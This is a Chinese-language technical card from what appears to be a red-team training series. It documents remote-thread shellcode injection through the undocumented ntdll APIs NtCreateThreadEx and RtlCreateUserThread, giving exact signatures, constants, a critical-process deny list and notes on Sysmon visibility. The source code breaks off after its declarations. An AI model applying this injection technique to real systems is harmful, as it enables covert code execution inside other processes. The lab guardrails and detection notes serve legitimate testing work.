# NtCreateThreadEx / RtlCreateUserThread 远程线程（R-C2X-16）
语言/运行时：C++17（MSVC 19.3x x64） ｜ 平台与架构：Windows 10 1809（build 17134）/ Windows 11 x64（AMD64） ｜ 依赖与版本：Windows SDK 10.0.22621、`kernel32.lib`、`ntdll.dll` 导出（未文档化原生 API，须按系统版本核对签名） ｜ 前提与权限：仅已授权隔离靶场或自有测试进程；注入端与目标同为 AMD64；对目标具有 `PROCESS_CREATE_THREAD`、`PROCESS_QUERY_INFORMATION`、`PROCESS_VM_OPERATION`、`PROCESS_VM_READ`、`PROCESS_VM_WRITE`（`0x43A`）；目标非 PPL/受保护进程；shellcode 仅自备无害测试桩 ｜ 动作：OpenProcess → 安全护栏与架构校验 → `GetModuleHandleW("ntdll.dll")` + `GetProcAddress` → `NtAllocateVirtualMemoryEx` → `NtWriteVirtualMemory` → 可选 `NtProtectVirtualMemory`（RW→RX）→ `NtCreateThreadEx(THREAD_ALL_ACCESS, ...)` 或 `RtlCreateUserThread`（`--api` 切换）→ 可选 `CREATE_SUSPENDED` + `NtResumeThread` → 等待与退出码判读 → 释放与关句柄 ｜ 占位符：`<TARGET_PID>`、`<SHELLCODE_FILE>`、`<LOG_LEVEL>`、`<CONFIG_FILE>` ｜ 证据状态：文档核对

## 用途与边界

本卡是 R-C2X-16 的完整可编译 C++17 单文件实现，源文件保存为 `NtCreateThreadEx与RtlCreateUserThread.cpp`（UTF-8 无 BOM）。与 R-C2X-14/15 走 `kernel32.dll` 的 `CreateRemoteThread` 不同，本卡直接从 `ntdll.dll` 解析原生导出：`NtAllocateVirtualMemoryEx`（7 参数，带扩展参数数组）分配远程内存、`NtWriteVirtualMemory` 写入自备测试桩，再按运行时选项 `--api ntcreatethreadex|rtlcreateuserthread` 走两条等价的远程线程创建路径；同时支持 `--mode rw-then-rx|rwx` 与 `--suspend`（`THREAD_CREATE_FLAGS_CREATE_SUSPENDED` / `CreateSuspended=TRUE` 加 `NtResumeThread`）。两条线程路径写完后均用 `WaitForSingleObject` 带超时等待、`GetExitCodeThread` 判读退出码，只有确认线程已终止才 `VirtualFreeEx` 释放远程页。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：占位符按 `命令行参数 > CSKF_* 环境变量 > JSON 配置文件字段 > 编译期默认宏` 合并，日志写到 `stderr`，退出码 0–4，短码取 D02 第 5.2 节取值。卡头、代码单元与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md) 的「代码卡」一节；`<SHELLCODE_FILE>` 长度上限沿用 D02 的 1 B–16 MiB，配置 JSON 上限 1 MiB，路径长度上限 260 字符。

安全边界与约定：

- 仅在已授权的隔离靶场、自有测试虚拟机或自有测试进程上运行；不向系统关键进程、PPL/受保护进程、第三方进程或生产主机注入。代码在 `OpenProcess` 之后读取目标映像名并命中 `system`、`registry`、`memcompression`、`smss.exe`、`csrss.exe`、`wininit.exe`、`services.exe`、`lsass.exe`、`winlogon.exe`、`svchost.exe`、`lsaiso.exe`、`dwm.exe` 时拒绝；再用 `NtQueryInformationProcess(ProcessProtectionInformation=0x3D)` 读取 `_PS_PROTECTION` 拒绝受保护/PPL 目标。这些是防误操作的护栏，不是安全边界：进程名可改名伪造，真正的隔离靠靶场与操作者确认。
- 位数一致：本卡要求注入端与目标的有效机器类型均为 `IMAGE_FILE_MACHINE_AMD64`（`0x8664`），由 `IsWow64Process2` 分别读取；注入端非 x64、目标为 WOW64/32 位或其他架构时在分配内存前退出 3（`E_VERIFY`）。32 位目标不在本卡范围。
- shellcode 仅自备无害测试桩，例如 x64 的 3 字节 `31 C0 C3`（`xor eax,eax; ret`）或 1 字节 `C3`（`ret`），在隔离机可用 PowerShell 生成：`[IO.File]::WriteAllBytes('C:\CSKF\lab\stub.bin', [byte[]](0x31,0xC0,0xC3))`。该桩只让远程线程立即返回、退出码预期为 0，不产生网络、文件或进程行为。本卡不提供真实 C2、下载器或规避安全软件的代码。
- 线程入口约定：`StartRoutine`/`StartAddress` 与 `Argument`/`StartParameter` 均传远程分配基址。x64 下线程起始执行时 `rip` 指向桩首字节、`rcx` 等于该基址；桩须位置无关，结束方式为 `ret` 或 `ExitThread`，不要调用 `ExitProcess`。未处理异常会按 Windows 默认策略终止目标进程，因此等待必须使用超时（默认 5000 ms，范围 100–600000 ms）而非 `INFINITE`。
- 原生 API 版本风险：`NtCreateThreadEx`、`RtlCreateUserThread`、`NtAllocateVirtualMemoryEx`、`NtWriteVirtualMemory`、`NtProtectVirtualMemory`、`NtResumeThread`、`NtQueryInformationProcess`、`NtTerminateThread` 均未由 Microsoft 作为稳定 Win32 API 文档化，`ntdll.dll` 导出存在性与参数布局须按目标 Windows 版本核对。本卡的原型对应 Windows 10 1809+ / Windows 11 x64：缺少 `NtAllocateVirtualMemoryEx` 时退出 3（`E_VERIFY`）；本卡不做 SSN 解析、直接系统调用或脱钩，仍通过 `GetProcAddress` 取 `ntdll` 导出，因此调用栈可被用户态钩子与 ETW 采集。

## 调用链关键约定与易错点

调用链与两条分支：

```text
OpenProcess(0x43A) → 目标映像名/PS_PROTECTION 护栏 → IsWow64Process2 架构校验
  → GetModuleHandleW("ntdll.dll") → GetProcAddress(逐项解析并记日志)
  → 读取 <SHELLCODE_FILE>（1 B–16 MiB）
  → NtAllocateVirtualMemoryEx(hProc, &base, &regionSize, MEM_COMMIT|MEM_RESERVE,
                             PAGE_READWRITE|PAGE_EXECUTE_READWRITE, nullptr, 0)
  → NtWriteVirtualMemory(hProc, base, buf, size, &written)   [核对 NTSTATUS 与 written]
  → [仅 rw-then-rx] NtProtectVirtualMemory(hProc, &base, &size, PAGE_EXECUTE_READ, &old)
  → FlushInstructionCache(hProc, base, size)
  ├─ --api ntcreatethreadex：NtCreateThreadEx(&hThread, THREAD_ALL_ACCESS, nullptr,
  │      hProc, base, base, CreateFlags, 0, 0, 0, nullptr)
  └─ --api rtlcreateuserthread：RtlCreateUserThread(hProc, nullptr, CreateSuspended,
         0, 0, 0, base, base, &hThread, &cid)
  → [仅 --suspend] NtResumeThread(hThread, &prevCount)
  → WaitForSingleObject(hThread, waitMs) → GetExitCodeThread → VirtualFreeEx → CloseHandle
```

1. **`NtAllocateVirtualMemoryEx` 的 7 个参数与 in/out 语义**（Windows 10 1809 / RS5 起提供；`ntifs.h` 中对应的 `ZwAllocateVirtualMemoryEx` 受 `NTDDI_VERSION >= NTDDI_WIN10_RS5` 约束）：`ProcessHandle`（需 `PROCESS_VM_OPERATION`）、`PVOID* BaseAddress`（输入 `nullptr` 由系统选址，输出实际基址）、`PSIZE_T RegionSize`（输入请求字节数，输出按页向上取整后的实际大小，例如 3 字节返回 4096）、`ULONG AllocationType`（`MEM_COMMIT | MEM_RESERVE = 0x3000`）、`ULONG PageProtection`（`PAGE_READWRITE=0x04` 或 `PAGE_EXECUTE_READWRITE=0x40`）、`PMEM_EXTENDED_PARAMETER ExtendedParameters` 与 `ULONG ExtendedParameterCount`。本卡传 `nullptr, 0`，即普通私有保留/提交分配，不请求地址要求、NUMA 节点或大页属性；在 64 位函数指针声明中把第 6 个参数写成 `PVOID` 与 `PMEM_EXTENDED_PARAMETER` 在 ABI 上等价（都是 8 字节指针），可避免依赖 SDK 条件宏。返回 `NTSTATUS`：成功为 `STATUS_SUCCESS`（`0x00000000`，`NT_SUCCESS` 判定为有符号 ≥ 0），失败常见 `STATUS_ACCESS_DENIED`（`0xC0000022`）、`STATUS_CONFLICTING_ADDRESSES`（`0xC0000018`）、`STATUS_NO_MEMORY`（`0xC0000017`）、`STATUS_INVALID_PARAMETER`（`0xC000000D`，例如给 `AllocationType`/`PageProtection` 传非法组合）。**易错点**：`BaseAddress` 与 `RegionSize` 都是指针，误传值会导致内核读非法地址或返回 `STATUS_INVALID_PARAMETER`；后续释放和写入应使用返回的 `base`，而保护变更可按 `payload.size()`（内核按页取整）传入。
2. **`NtWriteVirtualMemory` 的 5 个参数与短写**：`ProcessHandle`（需 `PROCESS_VM_WRITE`）、`PVOID BaseAddress`（目标进程地址）、`PVOID Buffer`（本地缓冲）、`SIZE_T NumberOfBytesToWrite`、`PSIZE_T NumberOfBytesWritten`（可选输出，本卡传入以核对实际写入字节）。它直接返回 `NTSTATUS`，不是 `WriteProcessMemory` 的 `BOOL + GetLastError`。成功时也必须核对 `written == payload.size()`，否则按 `E_VERIFY` 退出 3；常见失败为 `STATUS_ACCESS_DENIED`、`STATUS_PARTIAL_COPY`（`0x8000000D`，目标页不可写或进程已退出）、`STATUS_INVALID_HANDLE`（`0xC0000008`，目标进程已终止）。注意零字节写入在 NT 路径上可能跳过句柄权限检查，本卡先校验载荷 1 B–16 MiB，避免把零字节成功当成写权限证明。
3. **`NtCreateThreadEx` 的完整签名与 Windows 10/11 x64 参数个数差异**：x64 原生签名为 11 个参数：`NTSTATUS NTAPI NtCreateThreadEx(PHANDLE ThreadHandle, ACCESS_MASK DesiredAccess, PCOBJECT_ATTRIBUTES ObjectAttributes, HANDLE ProcessHandle, PVOID StartRoutine, PVOID Argument, ULONG CreateFlags, SIZE_T ZeroBits, SIZE_T StackSize, SIZE_T MaximumStackSize, PPS_ATTRIBUTE_LIST AttributeList)`。本卡按清单要求传 `DesiredAccess = THREAD_ALL_ACCESS`（`0x001FFFFF`）、`ObjectAttributes = nullptr`、`CreateFlags = 0`（或 `0x1` 挂起）、`ZeroBits = 0`、`StackSize = 0`、`MaximumStackSize = 0`（后两者为 0 时使用映像默认栈大小）、`AttributeList = nullptr`。**参数个数与宽度差异**：部分早期公开原型与 32 位资料只给 10 个参数（省略 Windows 8 起引入的第 11 个 `AttributeList`），或把第 7 个参数写成 `BOOL CreateSuspended`、把第 8–10 个参数写成 4 字节 `DWORD`；在 Windows 10/11 x64 上按 10 参数原型声明会导致第 11 个栈槽未初始化，内核把它当作 `PS_ATTRIBUTE_LIST*` 读取，常见 `STATUS_INVALID_PARAMETER`（`0xC000000D`）或目标崩溃；按 4 字节 `DWORD` 声明第 8–10 个参数会造成栈参数错位。x64 调用约定前 4 个参数走 `RCX/RDX/R8/R9`，其余 7 个走栈，因此 11 个参数的类型与宽度必须与系统版本一致，不能凭旧博客原型照抄。
4. **`RtlCreateUserThread` 等价路径**：10 个参数，`NTSTATUS NTAPI RtlCreateUserThread(HANDLE ProcessHandle, PSECURITY_DESCRIPTOR SecurityDescriptor, BOOLEAN CreateSuspended, ULONG StackZeroBits, SIZE_T StackReserved, SIZE_T StackCommit, PVOID StartAddress, PVOID StartParameter, PHANDLE ThreadHandle, PCLIENT_ID ClientID)`。`SecurityDescriptor` 传 `nullptr`、`StackZeroBits/StackReserved/StackCommit` 传 `0` 使用默认栈，`ClientID` 可传 `&cid` 取 `UniqueProcess`/`UniqueThread`。其内部最终也走到内核线程创建，但入口转换由 `ntdll!RtlUserThreadStart` 完成，因此与 `NtCreateThreadEx` 的起始地址、栈初始化和调用栈不同；`CreateSuspended` 是第 3 个参数（`BOOLEAN`，1 字节）而不是 `CreateFlags` 位掩码。返回句柄通常足够用于 `WaitForSingleObject`/`GetExitCodeThread`；失败同样返回 `NTSTATUS`。
5. **`CREATE_SUSPENDED` 标志与线程恢复**：`THREAD_CREATE_FLAGS_CREATE_SUSPENDED = 0x00000001` 传给 `NtCreateThreadEx` 的第 7 个参数，或 `TRUE` 传给 `RtlCreateUserThread` 的第 3 个参数。挂起态下新线程已建立但尚未执行入口，调用 `NtResumeThread(hThread, &prevCount)`（2 参数，输出此前挂起计数）后开始执行；也可使用 Win32 `ResumeThread`。本卡在 `--suspend` 时若恢复失败会尝试 `NtTerminateThread(hThread, 0)` 清理挂起线程，再释放远程页，避免留下挂起线程与可执行页。非挂起路径无需恢复。
6. **为什么 Sysmon 8 可能不覆盖全部原生调用**：Sysmon 事件 ID 8（`CreateRemoteThread`）文档定义为「一个进程在另一进程创建线程」，低量高信号，并给出 `StartAddress`、`StartModule`、`StartFunction`（后两者是推断值）；它依赖 Sysmon 驱动/ETW 对远程线程创建的采集与关联，而不是对 `kernel32!CreateRemoteThread` 一个导出函数的固定钩子。绕过 Win32 层直接调用 `ntdll!NtCreateThreadEx` 或 `ntdll!RtlCreateUserThread`（更不用说直接系统调用）时，是否记事件 8 取决于 Sysmon 版本、驱动回调与调用栈关联条件，不能假定「所有原生调用都产生 Sysmon 8」；反之，即使事件 8 缺失，`OpenProcess`（Sysmon 10，若启用）、内核线程创建遥测（`Microsoft-Windows-Kernel-Process`/线程通知回调）与 ETW-TI 的跨进程内存事件仍可能留下记录。不要把「Sysmon 8 未命中」当作无注入证据。
7. **关键常量与结构体偏移（x64，供核对与检测规则回填）**：

| 类别 | 名称 | 值 / 布局（Windows 10/11 x64） |
| --- | --- | --- |
| 访问权限 | `PROCESS_CREATE_THREAD` / `PROCESS_VM_OPERATION` / `PROCESS_VM_READ` / `PROCESS_VM_WRITE` / `PROCESS_QUERY_INFORMATION` / `PROCESS_QUERY_LIMITED_INFORMATION` | `0x2` / `0x8` / `0x10` / `0x20` / `0x400` / `0x1000`；本卡 `OpenProcess` 掩码合计 `0x43A`；`THREAD_ALL_ACCESS` = `0x001FFFFF` |
| 分配与保护 | `MEM_COMMIT` / `MEM_RESERVE` / `MEM_RELEASE`；`PAGE_READWRITE` / `PAGE_EXECUTE_READ` / `PAGE_EXECUTE_READWRITE` | `0x1000` / `0x2000` / `0x8000`；`0x04` / `0x20` / `0x40` |
| 线程创建标志 | `THREAD_CREATE_FLAGS_CREATE_SUSPENDED` / `SKIP_THREAD_ATTACH` / `HIDE_FROM_DEBUGGER` | `0x00000001` / `0x00000002` / `0x00000004` |
| NTSTATUS 常用值 | `STATUS_SUCCESS` / `STATUS_ACCESS_DENIED` / `STATUS_INVALID_HANDLE` / `STATUS_INVALID_PARAMETER` / `STATUS_NO_MEMORY` / `STATUS_CONFLICTING_ADDRESSES` / `STATUS_INVALID_PAGE_PROTECTION` / `STATUS_PROCESS_IS_TERMINATING` / `STATUS_PARTIAL_COPY` / `STATUS_NOT_SUPPORTED` | `0x00000000` / `0xC0000022` / `0xC0000008` / `0xC000000D` / `0xC0000017` / `0xC0000018` / `0xC0000045` / `0xC000010A` / `0x8000000D` / `0xC00000BB` |
| 查询与等待 | `ProcessProtectionInformation`；`STILL_ACTIVE`；`WAIT_OBJECT_0` / `WAIT_TIMEOUT` / `WAIT_FAILED` | `0x3D`（61）；`259`（`0x103`）；`0` / `0x102` / `0xFFFFFFFF` |
| `OBJECT_ATTRIBUTES`（48 字节） | `Length` +0x00(4)、`RootDirectory` +0x08(8)、`ObjectName` +0x10(8)、`Attributes` +0x18(4)、`SecurityDescriptor` +0x20(8)、`SecurityQualityOfService` +0x28(8) | 本卡传 `nullptr`；若自建须按 `InitializeObjectAttributes` 填 `Length=48` |
| `CLIENT_ID`（16 字节） | `UniqueProcess` +0x00(8)、`UniqueThread` +0x08(8) | `RtlCreateUserThread` 的可选输出 |
| `MEM_EXTENDED_PARAMETER`（16 字节） | `Type:8` 位域 +0x00(8)、联合体（`ULong64`/`Pointer`/`Size`/`Handle`/`ULong`）+0x08(8) | `NtAllocateVirtualMemoryEx` 的扩展参数数组元素；本卡不使用 |
| `PS_PROTECTION`（4 字节） | `Level` 字节 +0x00（低 3 位 `Type`、高 4 位 `Signer`、最高位 `Protected`），`Flags[3]` +0x01..0x03 | `Type != 0` 即受保护/PPL；护栏读取此值 |
| `PEB` / `TEB`（x64 常用偏移） | `PEB+0x02` `BeingDebugged`、`PEB+0x10` `ImageBaseAddress`、`PEB+0x20` `ProcessParameters`；`TEB+0x08` `StackBase`、`TEB+0x10` `StackLimit`、`TEB+0x60` `ProcessEnvironmentBlock` | 本卡代码不直接读 PEB/TEB；列出供检测侧判读内存区域与栈归属 |

## 配置、占位符与日志

占位符按 D02 第 2 节，只列本卡用到的项：

| 占位符 | 类型与默认值（D02） | JSON 字段 | 环境变量 | 编译期宏 | 命令行参数 | 本卡用途 |
| --- | --- | --- | --- | --- | --- | --- |
| `<TARGET_PID>` | uint32，默认 `1234`；十进制正整数，避开 PID 4 等系统进程 | `target_pid` | `CSKF_TARGET_PID` | `CSKF_TARGET_PID_DEFAULT` | `--pid` | 目标自建测试进程 PID；0、4、当前进程 PID、系统关键映像名与受保护进程被拒绝 |
| `<SHELLCODE_FILE>` | path，默认 `./payload/shellcode.bin`；原始字节文件 1 B–16 MiB，路径 ≤260 字符 | `shellcode_file` | `CSKF_SHELLCODE_FILE` | `CSKF_SHELLCODE_FILE_DEFAULT` | `--shellcode` | 自备无害测试桩文件；读取后校验非空、长度与读取字节数 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR` | `log_level` | `CSKF_LOG_LEVEL` | `CSKF_LOG_LEVEL_DEFAULT` | `--log-level` | 日志过滤级别，低于该级别的日志不写 |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；入口路径 `--config` > `CSKF_CONFIG` > `CSKF_CONFIG_DEFAULT`；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `CSKF_CONFIG_DEFAULT` | `--config` | 可选 JSON 配置；≤1 MiB，UTF-8 无 BOM，顶层须为对象 |

本卡自有程序选项（不是 D02 占位符，只从命令行读取）：`--api ntcreatethreadex|rtlcreateuserthread`（默认 `ntcreatethreadex`）、`--mode rw-then-rx|rwx`（默认 `rw-then-rx`）、`--suspend`（创建挂起线程后由 `NtResumeThread` 恢复，默认不挂起）、`--wait-ms 100..600000`（默认 `5000`）、`--selftest`（只校验配置、桩文件、日志格式与 `ntdll` 导出解析，不打开进程、不分配内存、不建线程）、`--help`（打印用法退出 0）。

合并顺序与示例：`--pid 4321` 覆盖 `CSKF_TARGET_PID=1234`，后者覆盖 JSON 的 `target_pid` 与宏默认；`--pid abc` 退出 1（`E_ARG`），`CSKF_TARGET_PID=abc` 退出 3（`E_VERIFY`）。PowerShell 临时设置：`$env:CSKF_TARGET_PID='1234'; $env:CSKF_SHELLCODE_FILE='C:\CSKF\lab\stub.bin'; $env:CSKF_LOG_LEVEL='DEBUG'`；Bash：`export CSKF_TARGET_PID=1234 CSKF_SHELLCODE_FILE='C:\CSKF\lab\stub.bin' CSKF_LOG_LEVEL=DEBUG`；编译宏示例 `cl ... /DCSKF_TARGET_PID_DEFAULT=1234 /DCSKF_SHELLCODE_FILE_DEFAULT=\"C:\\CSKF\\lab\\stub.bin\" /DCSKF_LOG_LEVEL_DEFAULT=\"INFO\"`（Bash 下单引号包住含双引号的宏值）。只在隔离靶场当前会话设置，不写入用户级或系统级环境变量。

隔离靶场 `cskf.json` 示例（仅本卡字段）：

```json
{
  "target_pid": 1234,
  "shellcode_file": "./payload/shellcode.bin",
  "log_level": "INFO"
}
```
条件：仅在隔离靶场的临时目录使用；`target_pid` 换成自建测试进程的实际 PID，`shellcode_file` 指向自备无害测试桩；该文件不含真实令牌、凭据与主机信息，测试后删除，不提交入库；解析器只接受扁平 UTF-8 JSON 对象（不含嵌套对象/数组与 `\u` 转义），非 ASCII 路径建议经此 JSON 提供，Windows 下 `main(int, char**)` 的命令行与环境变量按 ANSI 代码页传入。
检测/噪声：读取配置本身不产生目标侧改动；配置内容不写入日志（`config.loaded` 只含 PID、桩路径、模式、API 选择、超时与日志级别），未知字段忽略并只记一次计数告警，不打印字段名与字段值。

日志字段按 D02 第 4 节：`ts`（RFC 3339 UTC 毫秒，带 `Z`）、`level`、`component`（固定 `ntinject`）、`event`、`session_id`（固定空串）、`task_id`（固定空串）、`rc`（0–4）、`msg`（单行 ≤256 字节），可选 `err`、`bytes`（载荷读取与写入字节数）、`duration_ms`。事件名：`config.load`、`config.loaded`、`config.unknown`、`fatal`、`selftest.begin`、`selftest.ok`、`payload.load`、`payload.loaded`、`openprocess.ok`、`openprocess.fail`、`target.info`、`target.reject`、`arch.ok`、`arch.fail`、`protection.ok`、`protection.reject`、`api.resolved`、`api.fail`、`alloc.ok`、`alloc.fail`、`write.ok`、`write.fail`、`protect.ok`、`protect.skip`、`protect.fail`、`flush.ok`、`flush.warn`、`thread.created`、`thread.create_fail`、`thread.resumed`、`thread.resume_fail`、`thread.wait`、`thread.probe`、`thread.exited`、`cleanup.freed`、`cleanup.skip`。

一条虚构的 `ntcreatethreadex` + `rw-then-rx` 流程日志示例（时间戳、PID、地址与线程 ID 为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-22T08:00:00.123Z","level":"INFO","component":"ntinject","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config loaded: pid=1234 api=ntcreatethreadex mode=rw-then-rx wait_ms=5000 log_level=INFO"}
{"ts":"2026-12-22T08:00:00.130Z","level":"INFO","component":"ntinject","event":"openprocess.ok","session_id":"","task_id":"","rc":0,"msg":"process opened: pid=1234 access=0x43A","duration_ms":1}
{"ts":"2026-12-22T08:00:00.133Z","level":"INFO","component":"ntinject","event":"arch.ok","session_id":"","task_id":"","rc":0,"msg":"architecture match via IsWow64Process2: injector=0x8664 target=0x8664"}
{"ts":"2026-12-22T08:00:00.135Z","level":"INFO","component":"ntinject","event":"api.resolved","session_id":"","task_id":"","rc":0,"msg":"ntdll export resolved: NtAllocateVirtualMemoryEx=0x7FFB12001000"}
{"ts":"2026-12-22T08:00:00.140Z","level":"INFO","component":"ntinject","event":"alloc.ok","session_id":"","task_id":"","rc":0,"msg":"remote memory allocated: ntstatus=0x00000000 protect=PAGE_READWRITE (0x04) base=0x1F0000 size=3 region_size=4096"}
{"ts":"2026-12-22T08:00:00.145Z","level":"INFO","component":"ntinject","event":"write.ok","session_id":"","task_id":"","rc":0,"msg":"shellcode written: ntstatus=0x00000000 bytes=3","bytes":3}
{"ts":"2026-12-22T08:00:00.148Z","level":"INFO","component":"ntinject","event":"protect.ok","session_id":"","task_id":"","rc":0,"msg":"protection changed: ntstatus=0x00000000 old=0x04 new=0x20 (PAGE_EXECUTE_READ)"}
{"ts":"2026-12-22T08:00:00.150Z","level":"INFO","component":"ntinject","event":"thread.created","session_id":"","task_id":"","rc":0,"msg":"remote thread created via NtCreateThreadEx: ntstatus=0x00000000 tid=4321 start=0x1F0000 flags=0x0"}
{"ts":"2026-12-22T08:00:00.153Z","level":"INFO","component":"ntinject","event":"thread.exited","session_id":"","task_id":"","rc":0,"msg":"remote thread exited: code=0x0"}
{"ts":"2026-12-22T08:00:00.154Z","level":"INFO","component":"ntinject","event":"cleanup.freed","session_id":"","task_id":"","rc":0,"msg":"remote allocation released with MEM_RELEASE"}
```
条件：仅在已授权隔离靶场运行；日志写到 `stderr`，需要留存时由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行一个完整 JSON 对象，可用 `jq -c .` 校验。
检测/噪声：日志是本程序自产记录，不是系统遥测；日志不含桩内容与凭据，但 `msg` 含 PID、路径、原生函数地址、远程地址与线程 ID，属于本机操作留痕；被重定向到文件时该文件的创建/写入由调用方 shell 触发。

| 退出码 | 短码 | 触发场景（本卡程序实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | 正常完成（线程终止且远程内存已释放）；`--help`；`--selftest` 成功；等待超时后探测发现线程刚好结束并成功清理 |
| 1 | `E_ARG` | 未知参数或缺值、`--api`/`--mode` 非法、`--wait-ms`/`--pid` 非法十进制或越界、PID 为 0/4/当前进程 PID、路径为空或超 260 字符或非法 UTF-8、`log_level` 非枚举、显式配置不存在或不可读、命中系统关键映像名或 `PS_PROTECTION` 护栏、`OpenProcess` 返回 `ERROR_INVALID_PARAMETER` |
| 1 | `E_NOT_FOUND` | `<SHELLCODE_FILE>` 不存在（`ERROR_FILE_NOT_FOUND`/`ERROR_PATH_NOT_FOUND`） |
| 2 | `E_TIMEOUT` | `WaitForSingleObject` 超时且探测线程仍为 `STILL_ACTIVE`：跳过 `VirtualFreeEx`、关闭句柄、退出 2 |
| 2 | `E_INTERNAL` | `Nt*` 调用返回非权限/非参数类 `NTSTATUS`（如 `STATUS_NO_MEMORY`、`STATUS_INVALID_HANDLE`）；`NtAllocateVirtualMemoryEx` 缺失或目标进程提前退出；`WaitForSingleObject` 失败；桩读取 I/O 错误；清理阶段在目标存活时释放失败；意外异常 |
| 3 | `E_JSON` | 配置为空、超过 1 MiB、带 UTF-8 BOM、非 UTF-8、语法错误、重复键、顶层非对象、对象结束后有多余内容 |
| 3 | `E_VERIFY` | 环境变量 `CSKF_TARGET_PID` 非十进制整数；JSON 字段类型不符；注入端或目标非 AMD64；桩为空或超过 16 MiB；`NtWriteVirtualMemory` 短写；`STATUS_INVALID_PARAMETER`、`STATUS_INVALID_PAGE_PROTECTION`、`STATUS_PARTIAL_COPY`、`STATUS_BUFFER_TOO_SMALL`；必需 `ntdll` 导出缺失 |
| 4 | `E_PERM` | `OpenProcess` 返回 `ERROR_ACCESS_DENIED`（含 PPL/受保护进程与权限不足）；原生调用返回 `STATUS_ACCESS_DENIED`；桩文件或默认配置读取被拒 |

## 代码单元：完整可编译源码

下面一个代码块是完整可编译单元，保存为 `NtCreateThreadEx与RtlCreateUserThread.cpp`（UTF-8 无 BOM），自带 JSON 解析、UTF-8 校验、UTF-8/UTF-16 换算、JSON Lines 日志、NTSTATUS 判读与 RAII 清理，只依赖 Windows SDK 的 `windows.h`、`wow64apiset.h` 与 `kernel32.lib`，不依赖卡内未给出的自定义头文件、脚本或二进制；关键步骤、参数、NTSTATUS 分支与失败条件均写中文注释。

```cpp
// NtCreateThreadEx与RtlCreateUserThread.cpp
// R-C2X-16：经 ntdll 原生导出向自建测试进程写入并执行自备无害 shellcode（C++17，Windows 10/11 x64）
// 主流程：OpenProcess(0x43A) -> 映像名/PS_PROTECTION 护栏 -> IsWow64Process2 架构校验
//   -> GetModuleHandleW("ntdll.dll") + GetProcAddress -> NtAllocateVirtualMemoryEx
//   -> NtWriteVirtualMemory -> [rw-then-rx] NtProtectVirtualMemory -> FlushInstructionCache
//   -> NtCreateThreadEx(THREAD_ALL_ACCESS, ...) 或 RtlCreateUserThread（--api 切换）
//   -> [--suspend] NtResumeThread -> WaitForSingleObject -> GetExitCodeThread -> VirtualFreeEx
// 配置注入（D02）：命令行 > CSKF_* 环境变量 > JSON 字段 > 编译期 CSKF_*_DEFAULT 宏。
// 安全边界：仅已授权隔离靶场/自有测试进程；拒绝系统关键与 PPL/受保护进程，不做绕过；
//   <SHELLCODE_FILE> 仅放自备无害桩（如 x64 的 31 C0 C3：xor eax,eax; ret，或 C3：ret）。
//   x64 线程入口 = 远程基址，RCX 也等于该基址；桩须位置无关并以 ret/ExitThread 结束。
//   ntdll 原生导出未作为稳定 Win32 API 文档化，须按目标 Windows 版本核对签名。
#include <windows.h>
#include <wow64apiset.h>
#include <cctype>
#include <cstdint>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <ctime>
#include <stdexcept>
#include <string>
#include <vector>
// 编译期默认宏（D02 第 2 节，仅靶场默认值，不含真实地址或凭据）
#ifndef CSKF_TARGET_PID_DEFAULT
#define CSKF_TARGET_PID_DEFAULT 1234
#endif
#ifndef CSKF_SHELLCODE_FILE_DEFAULT
#define CSKF_SHELLCODE_FILE_DEFAULT "./payload/shellcode.bin"
#endif
#ifndef CSKF_LOG_LEVEL_DEFAULT
#define CSKF_LOG_LEVEL_DEFAULT "INFO"
#endif
#ifndef CSKF_CONFIG_DEFAULT
#define CSKF_CONFIG_DEFAULT "./cskf.json"
#endif

namespace {
using NTSTATUS = LONG; inline bool NtOk(NTSTATUS s) { return s >= 0; } // NT_SUCCESS：有符号 >= 0
// 与 ntdll/phnt x64 布局一致的结构（不用 winternl.h 以免与 SDK 声明冲突）
struct CskfObjAttrs { // OBJECT_ATTRIBUTES，x64 共 48 字节；本卡全传 nullptr
    ULONG Length; HANDLE RootDirectory; PVOID ObjectName; ULONG Attributes; PVOID SecurityDescriptor; PVOID SecurityQualityOfService;
}; struct CskfClientId { HANDLE UniqueProcess; HANDLE UniqueThread; }; // 16 字节
struct CskfPsProtection { UCHAR Level; UCHAR Flags[3]; }; // ProcessProtectionInformation=0x3D 返回 4 字节
// 原生导出函数指针：Windows 10 1809+ / Windows 11 x64。
// NtAllocateVirtualMemoryEx 第 6 个参数在 SDK 为 PMEM_EXTENDED_PARAMETER（8 字节指针），
// 此处用 PVOID 等价声明，本卡固定传 nullptr, 0（普通私有保留/提交分配）。
using PfnAllocEx = NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG, ULONG, PVOID, ULONG);
using PfnWriteVm = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, SIZE_T, PSIZE_T);
using PfnProtectVm = NTSTATUS(NTAPI*)(HANDLE, PVOID*, PSIZE_T, ULONG, PULONG);
// NtCreateThreadEx 为 11 参数（x64）：第 11 个 AttributeList 自 Win8 引入；
// 旧 10 参数原型或把第 8-10 参数写成 4 字节 DWORD 都会导致栈错位与 STATUS_INVALID_PARAMETER。
using PfnCreateThreadEx = NTSTATUS(NTAPI*)(PHANDLE, ACCESS_MASK, const CskfObjAttrs*, HANDLE,
                                           PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
using PfnRtlCreateUserThread = NTSTATUS(NTAPI*)(HANDLE, PVOID, BOOLEAN, ULONG, SIZE_T, SIZE_T,
                                                PVOID, PVOID, PHANDLE, CskfClientId*);
using PfnResumeThread = NTSTATUS(NTAPI*)(HANDLE, PULONG); using PfnTerminateThread = NTSTATUS(NTAPI*)(HANDLE, NTSTATUS);
using PfnQueryInfoProcess = NTSTATUS(NTAPI*)(HANDLE, ULONG, PVOID, ULONG, PULONG);
constexpr ULONG kSuspended = 0x00000001UL; // THREAD_CREATE_FLAGS_CREATE_SUSPENDED
constexpr ULONG kProtectInfo = 0x0000003DUL; // ProcessProtectionInformation
